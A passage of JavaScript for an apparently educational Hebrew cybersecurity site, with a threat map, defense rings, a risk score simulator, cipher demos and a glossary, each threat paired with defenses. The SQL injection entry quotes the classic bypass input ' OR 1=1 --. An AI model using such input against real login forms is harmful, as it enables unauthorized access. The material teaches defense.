  $$('.an-node').forEach((n) => n.classList.toggle('hit', hitSet.has(n.dataset.id)));
  $$('.an-link').forEach((l) => l.classList.toggle('hot', hotSet.has(l.dataset.id)));
  // also mark compromised nodes in main builder diagram
  $$('.node-group').forEach((g) => g.classList.toggle('compromised', hitSet.has(g.dataset.id)));

  $('#compromiseFill').style.width = `${stage.pct}%`;
  $('#compromisePct').textContent = `${stage.pct}%`;

  typeTerminal(stage.term);
  $('#killExplain').innerHTML = `
    <h5>${stage.icon} שלב ${i + 1}: ${stage.he} <span style="color:var(--muted);font-size:.8rem">(${stage.name})</span></h5>
    <p>${stage.explain}</p>
    <div class="defense-note">🛡️ <b>הגנה:</b> ${stage.defense}</div>`;
}

let typeTimer = null;
function typeTerminal(lines) {
  clearTimeout(typeTimer);
  const term = $('#killTerminal');
  term.innerHTML = '';
  let i = 0;
  function next() {
    if (i >= lines.length) {
      const c = document.createElement('span');
      c.className = 'term-cursor';
      term.appendChild(c);
      return;
    }
    const l = lines[i++];
    const span = document.createElement('div');
    span.className = l.t;
    span.textContent = l.text;
    term.appendChild(span);
    term.scrollTop = term.scrollHeight;
    typeTimer = setTimeout(next, 480);
  }
  next();
}

function playKill() {
  stopKill();
  let i = killIndex >= killChain.length - 1 ? 0 : killIndex + 1;
  gotoKill(i);
  killTimer = setInterval(() => {
    if (killIndex >= killChain.length - 1) {
      stopKill();
      return;
    }
    gotoKill(killIndex + 1);
  }, 3800);
}

function stopKill() {
  clearInterval(killTimer);
  killTimer = null;
}

/* =======================================================================
   6. מפת איומים
   ======================================================================= */
const threatData = [
  {
    title: 'פישינג', emoji: '🎣', color: '#4fe0c8', sev: 'גבוה',
    summary: 'הונאה שמסתמכת על אמון אנושי.',
    flow: [ ['✉️', 'מייל'], ['🖱️', 'לחיצה'], ['🔑', 'סיסמה נגנבת'], ['🚪', 'גישה'] ],
    how: 'התוקף שולח הודעה שנראית לגיטימית (בנק, מנהל, ספק) עם לינק לאתר מזויף. הקורבן מזין פרטים — והם נשלחים לתוקף.',
    exploit: ['שימוש בשם מותג אמין', 'תחושת דחיפות ("החשבון ננעל!")', 'דומיין דומה מאוד לאמיתי', 'טופס שמזין ישירות לתוקף'],
    defense: ['אימות דו-שלבי (MFA)', 'הדרכות עובדים', 'סימון מיילים חיצוניים', 'בדיקת כתובת הדומיין'],
  },
  {
    title: 'Malware', emoji: '🦠', color: '#7c8bff', sev: 'גבוה',
    summary: 'קוד זדוני שמתחבא בקבצים.',
    flow: [ ['📎', 'קובץ'], ['▶️', 'הרצה'], ['🔩', 'התקנה'], ['📡', 'שליטה'] ],
    how: 'תוכנה זדונית (וירוס, סוס טרויאני, תולעת) מוסתרת בקובץ או בהתקנה. ברגע שרצה, היא משתלטת, גונבת מידע או פותחת דלת אחורית.',
    exploit: ['הסוואה כקובץ תמים', 'ניצול חולשות לא מעודכנות', 'התפשטות אוטומטית ברשת', 'הסתרה מאנטי-וירוס'],
    defense: ['אנטי-וירוס / EDR', 'עדכוני מערכת שוטפים', 'הרשאות מוגבלות', 'sandbox לקבצים חשודים'],
  },
  {
    title: 'MITM', emoji: '🕵️', color: '#ffb84d', sev: 'בינוני',
    summary: 'מאזין מוצב בין שני צדדים.',
    flow: [ ['📶', 'רשת פתוחה'], ['🔀', 'ARP spoof'], ['👂', 'האזנה'], ['📖', 'קריאת מידע'] ],
    how: 'התוקף מציב את עצמו בין המשתמש לשרת (למשל ב-Wi-Fi ציבורי) וקורא או משנה את התעבורה בזמן אמת.',
    exploit: ['רשתות Wi-Fi לא מוצפנות', 'זיוף ARP ברשת מקומית', 'תעודות TLS מזויפות', 'שדרוג לאחור מ-HTTPS ל-HTTP'],
    defense: ['HTTPS / TLS בכל מקום', 'VPN ברשתות ציבוריות', 'HSTS', 'אימות תעודות'],
  },
  {
    title: 'DoS / DDoS', emoji: '🌊', color: '#ff5d6c', sev: 'בינוני',
    summary: 'הצפת השירות עד קריסה.',
    flow: [ ['🤖', 'botnet'], ['🌊', 'הצפה'], ['📉', 'עומס'], ['💥', 'קריסה'] ],
    how: 'שיטפון של בקשות מרשת מחשבים נגועים (botnet) מציף את השרת עד שהוא לא מסוגל לשרת משתמשים אמיתיים.',
    exploit: ['אלפי מקורות במקביל', 'ניצול פרוטוקולים (SYN, UDP, DNS amplification)', 'בקשות "יקרות" למעבד', 'הסחה למתקפה אחרת'],
    defense: ['Rate limiting', 'CDN / DDoS scrubbing', 'Load balancers', 'ניטור תעבורה בזמן אמת'],
  },
  {
    title: 'SQL Injection', emoji: '💉', color: '#a479ff', sev: 'קריטי',
    summary: 'הזרקת פקודות למסד הנתונים.',
    flow: [ ['⌨️', 'קלט זדוני'], ['🗄️', 'שאילתה'], ['🔓', 'עקיפת אימות'], ['📤', 'דליפה'] ],
    how: "התוקף מזין קלט כמו ' OR 1=1 -- לשדה טופס. אם האפליקציה לא מסננת, הקלט הופך לחלק מפקודת SQL ומריץ מה שהתוקף רוצה.",
    exploit: ['שדות קלט לא מסוננים', 'שרשור מחרוזות לשאילתה', 'עקיפת מסך התחברות', 'שליפת כל הטבלאות'],
    defense: ['Prepared statements / פרמטרים', 'ולידציה וסינון קלט', 'הרשאות DB מינימליות', 'WAF'],
  },
  {
    title: 'XSS', emoji: '📜', color: '#5ad0e6', sev: 'גבוה',
    summary: 'הזרקת סקריפט לדף שאחרים רואים.',
    flow: [ ['✍️', 'תגובה זדונית'], ['🌐', 'נטען לדף'], ['🖥️', 'רץ בדפדפן'], ['🍪', 'גניבת עוגייה'] ],
    how: 'התוקף מזריק קוד JavaScript לתוך תוכן שהאתר מציג (תגובה, פרופיל). כשמשתמש אחר טוען את הדף, הקוד רץ בדפדפן שלו.',
    exploit: ['תוכן משתמש לא מסונן', 'גניבת עוגיות סשן', 'הפניה לאתר זדוני', 'התחזות למשתמש'],
    defense: ['Escaping של פלט', 'Content-Security-Policy', 'עוגיות HttpOnly', 'סינון קלט/פלט'],
  },
  {
    title: 'Ransomware', emoji: '🔒', color: '#ff8fb0', sev: 'קריטי',
    summary: 'הצפנת קבצים ודרישת כופר.',
    flow: [ ['📧', 'חדירה'], ['🔐', 'הצפנה'], ['💰', 'דרישת כופר'], ['⏰', 'שעון מתקתק'] ],
    how: 'התוכנה מצפינה את כל הקבצים בארגון ודורשת תשלום (בד"כ בקריפטו) עבור מפתח הפענוח. עד אז — הכל נעול.',
    exploit: ['הצפנה חזקה שאי אפשר לשבור', 'מחיקת גיבויים לפני ההצפנה', 'התפשטות מהירה ברשת', 'לחץ זמן פסיכולוגי'],
    defense: ['גיבויים מנותקים (offline)', 'הפרדת רשתות', 'EDR + ניטור', 'תוכנית תגובה לאירוע'],
  },
  {
    title: 'Brute Force', emoji: '🔨', color: '#ffb84d', sev: 'בינוני',
    summary: 'ניחוש סיסמאות בכמות.',
    flow: [ ['📖', 'רשימת סיסמאות'], ['🔁', 'ניסיונות'], ['✅', 'התאמה'], ['🚪', 'כניסה'] ],
    how: 'התוקף מנסה אלפי או מיליוני סיסמאות אוטומטית עד שאחת עובדת. סיסמאות חלשות או נפוצות נשברות בשניות.',
    exploit: ['סיסמאות קצרות/נפוצות', 'אין נעילת חשבון', 'שימוש חוזר בסיסמאות', 'שירותי RDP/SSH חשופים'],
    defense: ['סיסמאות חזוקות + MFA', 'נעילה אחרי כישלונות', 'CAPTCHA / rate limit', 'ניטור התחברויות חריגות'],
  },
  {
    title: 'Privilege Escalation', emoji: '⬆️', color: '#c07dff', sev: 'גבוה',
    summary: 'הפיכת משתמש רגיל למנהל.',
    flow: [ ['👤', 'משתמש רגיל'], ['🔍', 'חולשה'], ['👑', 'הרשאות מנהל'], ['🎛️', 'שליטה מלאה'] ],
    how: 'אחרי חדירה ראשונית עם הרשאות נמוכות, התוקף מנצל חולשה כדי להפוך ל-admin/root ולקבל שליטה מלאה על המערכת.',
    exploit: ['חולשות בקרנל/שירות', 'הגדרות שגויות (misconfig)', 'סיסמאות שמורות בטקסט', 'הרשאות רחבות מדי'],
    defense: ['עקרון ההרשאה המינימלית', 'עדכוני אבטחה', 'ניטור שינויי הרשאות', 'הקשחת מערכת'],
  },
  {
    title: 'Zero-Day', emoji: '🕳️', color: '#ff5d6c', sev: 'קריטי',
    summary: 'ניצול חולשה שאין לה עדיין תיקון.',
    flow: [ ['🔬', 'גילוי חולשה'], ['🧪', 'פיתוח exploit'], ['💥', 'ניצול'], ['🤫', 'לפני שיש תיקון'] ],
    how: 'חולשה שהיצרן עדיין לא מכיר או לא הספיק לתקן. אין עדכון שמגן — לכן היא יקרה ומסוכנת במיוחד.',
    exploit: ['אין חתימה מוכרת לזיהוי', 'חלון זמן לפני תיקון', 'נמכר ביוקר בשוק השחור', 'עוקף הגנות מבוססות-חתימה'],
    defense: ['הגנה שכבתית (defense in depth)', 'זיהוי מבוסס-התנהגות', 'עדכון מהיר כשיוצא תיקון', 'צמצום משטח תקיפה'],
  },
  {
    title: 'Exfiltration', emoji: '📤', color: '#34c759', sev: 'קריטי',
    summary: 'הוצאת מידע רגיש החוצה.',
    flow: [ ['🗄️', 'איסוף מידע'], ['📦', 'אריזה'], ['🔀', 'הסוואה'], ['☁️', 'שליחה החוצה'] ],
    how: 'השלב האחרון של פריצה: התוקף אוסף את המידע היקר ומוציא אותו מהרשת — לרוב מוסווה בתוך תעבורה תמימה.',
    exploit: ['הסוואה כתעבורת HTTPS/DNS', 'העברה איטית שלא מעוררת חשד', 'הצפנת המידע היוצא', 'שימוש בשירותי ענן לגיטימיים'],
    defense: ['DLP (מניעת דליפת מידע)', 'ניטור תעבורה יוצאת', 'הצפנת נתונים במנוחה', 'בקרת גישה הדוקה'],
  },
  {
    title: 'Insider Threat', emoji: '🎭', color: '#6bb8ff', sev: 'גבוה',
    summary: 'האיום מגיע מבפנים.',
    flow: [ ['🧑‍💼', 'גורם פנימי'], ['🔓', 'גישה לגיטימית'], ['📥', 'העתקת מידע'], ['🚶', 'יציאה'] ],
    how: 'עובד, ספק או שותף עם גישה לגיטימית מנצל אותה לרעה — בזדון או ברשלנות. קשה לזהות כי הגישה "חוקית".',
    exploit: ['גישה לגיטימית לנתונים', 'היכרות עם המערכות מבפנים', 'עקיפת הגנות היקפיות', 'קושי בזיהוי'],
    defense: ['הרשאה מינימלית', 'ניטור פעילות משתמשים', 'הפרדת תפקידים', 'תהליכי עזיבה מסודרים'],
  },
];

let threatFlowTimer = null;

function initThreats() {
  const grid = $('#threatGrid');
  const sevColor = { קריטי: '#ff5d6c', גבוה: '#ffb84d', בינוני: '#7c8bff' };
  threatData.forEach((t, i) => {
    const btn = document.createElement('button');
    btn.className = 'node';
    btn.style.setProperty('--node-color', t.color);
    btn.innerHTML = `
      <span class="sev-tag" style="background:${sevColor[t.sev]}22;color:${sevColor[t.sev]}">${t.sev}</span>
      <span class="node-emoji">${t.emoji}</span>
      <strong>${t.title}</strong>
      <span>${t.summary}</span>`;
    btn.addEventListener('click', () => setActiveThreat(i));
    grid.appendChild(btn);
  });
  setActiveThreat(0);
}

function setActiveThreat(index) {
  $$('.node', $('#threatGrid')).forEach((n, i) => n.classList.toggle('active', i === index));
  const t = threatData[index];
  const flowHtml = t.flow
    .map(
      (f, i) =>
        `<div class="flow-node" data-fi="${i}"><span class="fn-icon">${f[0]}</span>${f[1]}</div>${
          i < t.flow.length - 1 ? '<span class="flow-arrow" data-ai="' + i + '">◀</span>' : ''
        }`
    )
    .join('');

  $('#infoPanel').innerHTML = `
    <h4>${t.emoji} ${t.title}</h4>
    <p>${t.how}</p>
    <div class="flow-mini">${flowHtml}</div>
    <div class="info-block attack">
      <h6>💀 איך התוקף מנצל</h6>
      <ul>${t.exploit.map((e) => `<li>${e}</li>`).join('')}</ul>
    </div>
    <div class="info-block defense">
      <h6>🛡️ איך מתגוננים</h6>
      <ul>${t.defense.map((d) => `<li>${d}</li>`).join('')}</ul>
    </div>`;

  animateThreatFlow();
}

function animateThreatFlow() {
  clearInterval(threatFlowTimer);
  const nodes = $$('.flow-node', $('#infoPanel'));
  const arrows = $$('.flow-arrow', $('#infoPanel'));
  let step = 0;
  const total = nodes.length;
  function tick() {
    nodes.forEach((n, i) => n.classList.toggle('lit', i <= step));
    arrows.forEach((a, i) => a.classList.toggle('lit', i < step));
    step++;
    if (step > total) {
      step = 0;
      nodes.forEach((n) => n.classList.remove('lit'));
      arrows.forEach((a) => a.classList.remove('lit'));
    }
  }
  tick();
  threatFlowTimer = setInterval(tick, 750);
}

/* =======================================================================
   7. הגנה לעומק (טבעות)
   ======================================================================= */
const defenseLayers = [
  { r: 172, color: '#ff5d6c', label: 'מדיניות ואנשים', icon: '📋',
    desc: 'הבסיס של הכל: נהלים, הדרכות מודעות, ובקרת גישה. הטכנולוגיה הכי טובה נשברת מול עובד שלא הודרך.',
    items: ['הדרכות פישינג', 'מדיניות סיסמאות', 'תגובה לאירועים', 'הפרדת תפקידים'] },
  { r: 142, color: '#ffb84d', label: 'היקף (Perimeter)', icon: '🧱',
    desc: 'הקו החיצוני שמפריד בין הארגון לאינטרנט. חוסם תעבורה לא מורשית לפני שהיא נכנסת.',
    items: ['Firewall', 'IPS/IDS', 'VPN', 'סינון תעבורה'] },
  { r: 114, color: '#a479ff', label: 'רשת (Network)', icon: '🔀',
    desc: 'בתוך הרשת: חלוקה לאזורים (segmentation) שמונעת מתוקף שחדר לנוע חופשי לכל מקום.',
    items: ['VLAN / segmentation', 'NAC', 'ניטור תעבורה', 'Zero Trust'] },
  { r: 86, color: '#7c8bff', label: 'מארח (Host)', icon: '🖥️',
    desc: 'הגנה על כל מחשב ושרת בנפרד — כי חלק מהמתקפות עוקפות את ההיקף.',
    items: ['EDR / אנטי-וירוס', 'הקשחה (hardening)', 'עדכוני אבטחה', 'חומת אש מקומית'] },
  { r: 58, color: '#4fe0c8', label: 'אפליקציה', icon: '📦',
    desc: 'קוד מאובטח: ולידציה של קלט, ניהול הרשאות ובדיקות אבטחה — כדי שהיישום עצמו לא יהיה החולשה.',
    items: ['Secure coding', 'WAF', 'בדיקות חדירה', 'ניהול הרשאות'] },
  { r: 30, color: '#3ddc84', label: 'נתונים (Data)', icon: '🗄️',
    desc: 'הנכס היקר ביותר במרכז. גם אם התוקף חצה את כל השכבות — נתונים מוצפנים חסרי ערך בלעדיו.',
    items: ['הצפנה במנוחה ובתנועה', 'בקרת גישה', 'DLP', 'גיבויים'] },
];

function initDefenseRings() {
  const svg = $('#defenseRings');
  const cx = 180;
  const cy = 180;
  defenseLayers.forEach((l, i) => {
    const circle = svgEl('circle', {
      class: 'ring', cx, cy, r: l.r,
      fill: l.color, 'fill-opacity': 0.16 + i * 0.05, stroke: l.color,
      'stroke-width': 1.5, 'stroke-opacity': 0.7, 'data-i': i,
    });
    circle.addEventListener('click', () => selectRing(i));
    svg.appendChild(circle);
    const label = svgEl('text', { class: 'ring-label', x: cx, y: cy - l.r + 15, 'data-i': i });
    label.textContent = `${l.icon} ${l.label}`;
    label.style.pointerEvents = 'none';
    svg.appendChild(label);
  });
  selectRing(0);
}

function selectRing(i) {
  $$('#defenseRings .ring').forEach((r, idx) => r.classList.toggle('active', idx === i));
  const l = defenseLayers[i];
  $('#defenseDetail').innerHTML = `
    <h4><span class="layer-color-tag" style="background:${l.color}"></span>${l.icon} ${l.label}</h4>
    <p>${l.desc}</p>
    <ul>${l.items.map((it) => `<li>${it}</li>`).join('')}</ul>
    <p style="color:var(--muted-2);font-size:.82rem;margin-top:14px">שכבה ${i + 1} מתוך ${defenseLayers.length} — התוקף חייב לחצות את כולן כדי להגיע לנתונים.</p>`;
}

/* =======================================================================
   8. סימולטור סיכון
   ======================================================================= */
const riskControls = [
  { id: 'mfa', label: 'אימות דו-שלבי (MFA)', desc: 'חוסם 99% מהשתלטות על חשבונות', weight: 1.4, value: 60 },
  { id: 'patch', label: 'עדכוני אבטחה', desc: 'סוגר חולשות ידועות לפני שמנצלים', weight: 1.3, value: 55 },
  { id: 'backup', label: 'גיבויים מנותקים', desc: 'קו ההגנה מול Ransomware', weight: 1.2, value: 70 },
  { id: 'monitor', label: 'ניטור וזיהוי', desc: 'תופס מתקפה בזמן אמת', weight: 1.1, value: 45 },
  { id: 'segment', label: 'הפרדת רשתות', desc: 'עוצר תנועה רוחבית של תוקף', weight: 1.0, value: 40 },
  { id: 'training', label: 'הדרכות עובדים', desc: 'החוליה האנושית — לרוב החלשה', weight: 1.2, value: 50 },
];

function initRisk() {
  const wrap = $('#riskControls');
  riskControls.forEach((c) => {
    const div = document.createElement('div');
    div.className = 'risk-ctrl';
    div.innerHTML = `
      <label><span>${c.label}</span><span id="val-${c.id}">${c.value}%</span></label>
      <input type="range" id="risk-${c.id}" min="0" max="100" value="${c.value}" />
      <small>${c.desc}</small>`;
    wrap.appendChild(div);
    $(`#risk-${c.id}`, div).addEventListener('input', (e) => {
      c.value = +e.target.value;
      $(`#val-${c.id}`).textContent = `${c.value}%`;
      updateRisk();
    });
  });
  updateRisk();
}

function updateRisk() {
  const totalWeight = riskControls.reduce((s, c) => s + c.weight, 0);
  const score = Math.round(
    riskControls.reduce((s, c) => s + c.value * c.weight, 0) / totalWeight
  );
  $('#scoreValue').textContent = score;

  const circ = 2 * Math.PI * 82;
  const fill = $('#gaugeFill');
  fill.style.strokeDashoffset = circ * (1 - score / 100);

  let color, grade, title, advice;
  if (score >= 80) {
    color = '#3ddc84'; grade = 'A'; title = 'חוסן גבוה';
    advice = 'מצוין — הבקרות המרכזיות פעילות. המשיכו לתרגל תגובה לאירועים.';
  } else if (score >= 60) {
    color = '#4fe0c8'; grade = 'B'; title = 'מצב סביר';
    advice = 'בסיס טוב, אך יש פערים. חזקו את השכבות עם הציון הנמוך ביותר.';
  } else if (score >= 40) {
    color = '#ffb84d'; grade = 'C'; title = 'חשוף';
    advice = 'המערכת פגיעה. התחילו מ-MFA, עדכונים וגיבויים — הכי הרבה תמורה למאמץ.';
  } else {
    color = '#ff5d6c'; grade = 'D'; title = 'סיכון קריטי';
    advice = 'חשופים מאוד. כל וקטור תקיפה בסיסי יצליח. נדרש טיפול מיידי.';
  }
  fill.style.stroke = color;
  $('#scoreValue').style.color = color;
  $('#scoreGrade').textContent = 'ציון ' + grade;
  $('#scoreTitle').textContent = title;
  $('#scoreAdvice').textContent = advice;

  $('#riskBreakdown').innerHTML = riskControls
    .map(
      (c) =>
        `<div class="rb-row"><span>${c.label.split(' (')[0]}</span><div class="rb-bar"><i style="width:${c.value}%"></i></div><b>${c.value}</b></div>`
    )
    .join('');
}

/* =======================================================================
   9. קריפטוגרפיה
   ======================================================================= */
function initCrypto() {
  const select = $('#cipherSelect');
  const shiftWrap = $('#shiftWrap');
  const shiftRange = $('#shiftRange');

  function toggleShift() {
    shiftWrap.style.display = select.value === 'caesar' ? 'flex' : 'none';
  }
  select.addEventListener('change', () => {
    toggleShift();
    applyCipher();
  });
  shiftRange.addEventListener('input', () => {
    $('#shiftVal').textContent = shiftRange.value;
    applyCipher();
  });
  $('#applyCipher').addEventListener('click', applyCipher);
  $('#plainText').addEventListener('input', applyCipher);
  toggleShift();
  applyCipher();
}

function applyCipher() {
  const text = $('#plainText').value;
  const method = $('#cipherSelect').value;
  const shift = +$('#shiftRange').value;
  let output = '';
  let explain = '';

  if (method === 'caesar') {
    output = caesar(text, shift);
    explain = `<b>Caesar Cipher</b> מזיז כל אות ב-${shift} מקומות באלף-בית. למשל <b>a → ${caesar('a', shift)}</b>. הצפנה עתיקה וקלה לשבירה — יש רק 25 אפשרויות הזזה, אז תוקף פשוט מנסה את כולן.`;
  } else if (method === 'rot13') {
    output = caesar(text, 13);
    explain = `<b>ROT13</b> הוא Caesar עם הזזה קבועה של 13. הפעלה כפולה מחזירה את המקור. משמש להסתרה קלה, <b>לא</b> לאבטחה אמיתית.`;
  } else if (method === 'xor') {
    const key = 'cyber';
    output = Array.from(text)
      .map((ch, i) => ch.charCodeAt(0) ^ key.charCodeAt(i % key.length))
      .map((n) => n.toString(16).padStart(2, '0'))
      .join(' ');
    explain = `<b>XOR</b> משלב כל תו עם מפתח (כאן: "cyber") באמצעות פעולת XOR ביט-אחר-ביט. אותו מפתח גם מצפין וגם מפענח. חזק רק אם המפתח ארוך, אקראי וחד-פעמי.`;
  } else if (method === 'base64') {
    output = btoa(unescape(encodeURIComponent(text)));
    explain = `⚠️ <b>Base64 הוא קידוד, לא הצפנה!</b> הוא רק ממיר טקסט לפורמט אחר וכל אחד יכול לפענח אותו מיידית. טעות נפוצה לחשוב שזה מגן על מידע.`;
  } else if (method === 'hash') {
    output = simpleHash(text);
    explain = `<b>Hash</b> הוא פונקציה <b>חד-כיוונית</b>: קל לחשב, בלתי אפשרי להפוך בחזרה. משמש לאחסון סיסמאות (משווים hash-ים) ולבדיקת שלמות קבצים. שינוי תו אחד משנה את כל הפלט. (זהו דמו — לא SHA-256 אמיתי.)`;
  }
  $('#cryptoOutput').textContent = output || '—';
  $('#cryptoExplain').innerHTML = explain;
}

function caesar(text, shift) {
  return Array.from(text)
    .map((ch) => {
      const code = ch.charCodeAt(0);
      if (code >= 97 && code <= 122) return String.fromCharCode(((code - 97 + shift) % 26) + 97);
      if (code >= 65 && code <= 90) return String.fromCharCode(((code - 65 + shift) % 26) + 65);
      return ch;
    })
    .join('');
}

function simpleHash(text) {
  // FNV-1a 32bit ×2 עם seed שונה → 64 סיביות הקסה (דמו חינוכי בלבד)
  const fnv = (str, seed) => {
    let h = seed >>> 0;
    for (let i = 0; i < str.length; i++) {
      h ^= str.charCodeAt(i);
      h = Math.imul(h, 0x01000193);
    }
    return (h >>> 0).toString(16).padStart(8, '0');
  };
  return (fnv(text, 0x811c9dc5) + fnv(text, 0x1b873593)).replace(/(.{16})/g, '$1');
}

/* =======================================================================
   10. מסלול למידה + מילון
   ======================================================================= */
const timelineData = [
  ['01', 'בסיסי רשת', 'IP, פורטים, מודל OSI ואיך מידע זורם'],
  ['02', 'הקשחה והגנה', 'Firewall, VPN, סגמנטציה והרשאות'],
  ['03', 'זיהוי איומים', 'לוגים, ניטור, IDS/IPS ואנליזה'],
  ['04', 'קריפטוגרפיה', 'הצפנה, hashing, מפתחות ותעודות'],
  ['05', 'תקיפה אתית', 'Recon, ניצול חולשות, pentest'],
  ['06', 'תגובה לאירוע', 'זיהוי, בלימה, שחזור והפקת לקחים'],
];

function initTimeline() {
  $('#timeline').innerHTML = timelineData
    .map(
      ([num, title, desc]) =>
        `<div class="timeline-item"><strong>${num}</strong><span>${title}</span><small>${desc}</small></div>`
    )
    .join('');
}

const glossary = [
  ['Firewall', 'מערכת שמסננת תעבורת רשת לפי חוקים, וחוסמת גישה לא מורשית.'],
  ['Port / פורט', 'מספר (0–65535) שמזהה שירות ספציפי על מחשב — כמו דלת ממוספרת.'],
  ['DMZ', 'אזור רשת מבודד שחשוף לאינטרנט אך מופרד מהרשת הפנימית.'],
  ['VLAN', 'חלוקה לוגית של רשת פיזית אחת לכמה רשתות מבודדות.'],
  ['OSI Model', 'מודל 7 שכבות שמתאר איך מידע עובר ברשת, מכבל ועד אפליקציה.'],
  ['TCP / UDP', 'פרוטוקולי תעבורה: TCP אמין ומסודר, UDP מהיר אך ללא הבטחה.'],
  ['Payload', 'ה"מטען" הזדוני — הקוד שהתוקף רוצה שירוץ על היעד.'],
  ['Backdoor', 'דלת אחורית שהתוקף מתקין כדי לחזור למערכת מתי שירצה.'],
  ['C2 (Command & Control)', 'תשתית שדרכה התוקף שולט מרחוק במחשבים שנפרצו.'],
  ['Exfiltration', 'הוצאת מידע רגיש מהרשת החוצה אל התוקף.'],
  ['Lateral Movement', 'תנועה רוחבית — מעבר של תוקף ממחשב אחד לאחר בתוך הרשת.'],
  ['Privilege Escalation', 'העלאת הרשאות ממשתמש רגיל למנהל/root.'],
  ['Phishing', 'הונאה שמפתה משתמשים למסור מידע או ללחוץ על קישור זדוני.'],
  ['MITM', 'Man-in-the-Middle — האזנה/שינוי תעבורה בין שני צדדים.'],
  ['Ransomware', 'תוכנה שמצפינה קבצים ודורשת כופר עבור מפתח הפענוח.'],
  ['Zero-Day', 'חולשה שאין לה עדיין תיקון — מסוכנת במיוחד.'],
  ['MFA / 2FA', 'אימות דו-שלבי — דורש גם סיסמה וגם גורם נוסף (קוד/מכשיר).'],
  ['Hash', 'פונקציה חד-כיוונית שממירה קלט לטביעת אצבע קבועה.'],
  ['Encryption', 'הפיכת מידע לבלתי קריא ללא מפתח פענוח.'],
  ['TLS / SSL', 'פרוטוקול שמצפין תעבורה בין דפדפן לשרת (ה-S ב-HTTPS).'],
  ['nmap', 'כלי סריקה שמגלה אילו פורטים ושירותים פתוחים על יעד.'],
  ['EDR', 'Endpoint Detection & Response — הגנה וזיהוי מתקדם על עמדות קצה.'],
  ['DLP', 'Data Loss Prevention — מניעת דליפת מידע רגיש החוצה.'],
  ['Zero Trust', 'גישה שבה אף אחד לא נחשב אמין כברירת מחדל — מאמתים כל בקשה.'],
  ['Botnet', 'רשת מחשבים נגועים שהתוקף שולט בהם, למשל למתקפת DDoS.'],
  ['SQL Injection', 'הזרקת פקודות למסד נתונים דרך קלט לא מסונן.'],
  ['XSS', 'הזרקת סקריפט לדף אינטרנט שרץ אצל משתמשים אחרים.'],
  ['SIEM', 'מערכת שמרכזת לוגים מכל הארגון ומזהה אירועי אבטחה.'],
];

function initGlossary() {
  const grid = $('#glossaryGrid');
  grid.innerHTML = glossary
    .map(
      ([term, def]) =>
        `<div class="glossary-item" data-term="${term.toLowerCase()} ${def}"><b>${term}</b><p>${def}</p></div>`
    )
    .join('');
  $('#glossarySearch').addEventListener('input', (e) => {
    const q = e.target.value.trim().toLowerCase();
    $$('.glossary-item', grid).forEach((it) => {
      it.classList.toggle('hidden', q && !it.dataset.term.includes(q));
    });
  });
}

/* =======================================================================
   11. ניווט, גלילה חלקה, reveal
   ======================================================================= */
function initNav() {
  $$('[data-scroll]').forEach((btn) => {
    btn.addEventListener('click', () => {
      $('#' + btn.dataset.scroll)?.scrollIntoView({ behavior: 'smooth', block: 'start' });
    });
  });
  const nav = $('#navLinks');
  $('#navToggle').addEventListener('click', () => nav.classList.toggle('open'));
  $$('a', nav).forEach((a) => a.addEventListener('click', () => nav.classList.remove('open')));

  const io = new IntersectionObserver(
    (entries) => entries.forEach((e) => e.isIntersecting && e.target.classList.add('in-view')),
    { threshold: 0.08 }
  );
  $$('.card, .part-divider').forEach((el) => io.observe(el));
}

/* =======================================================================
   INIT
   ======================================================================= */
document.addEventListener('DOMContentLoaded', () => {
  initMatrix();
  initHeroNetwork();
  initHeroStats();
  initNetworkBuilder();
  initOSI();
  initPorts();
  initKillChain();
  initThreats();
  initDefenseRings();
  initRisk();
  initCrypto();
  initTimeline();
  initGlossary();
  initNav();
});
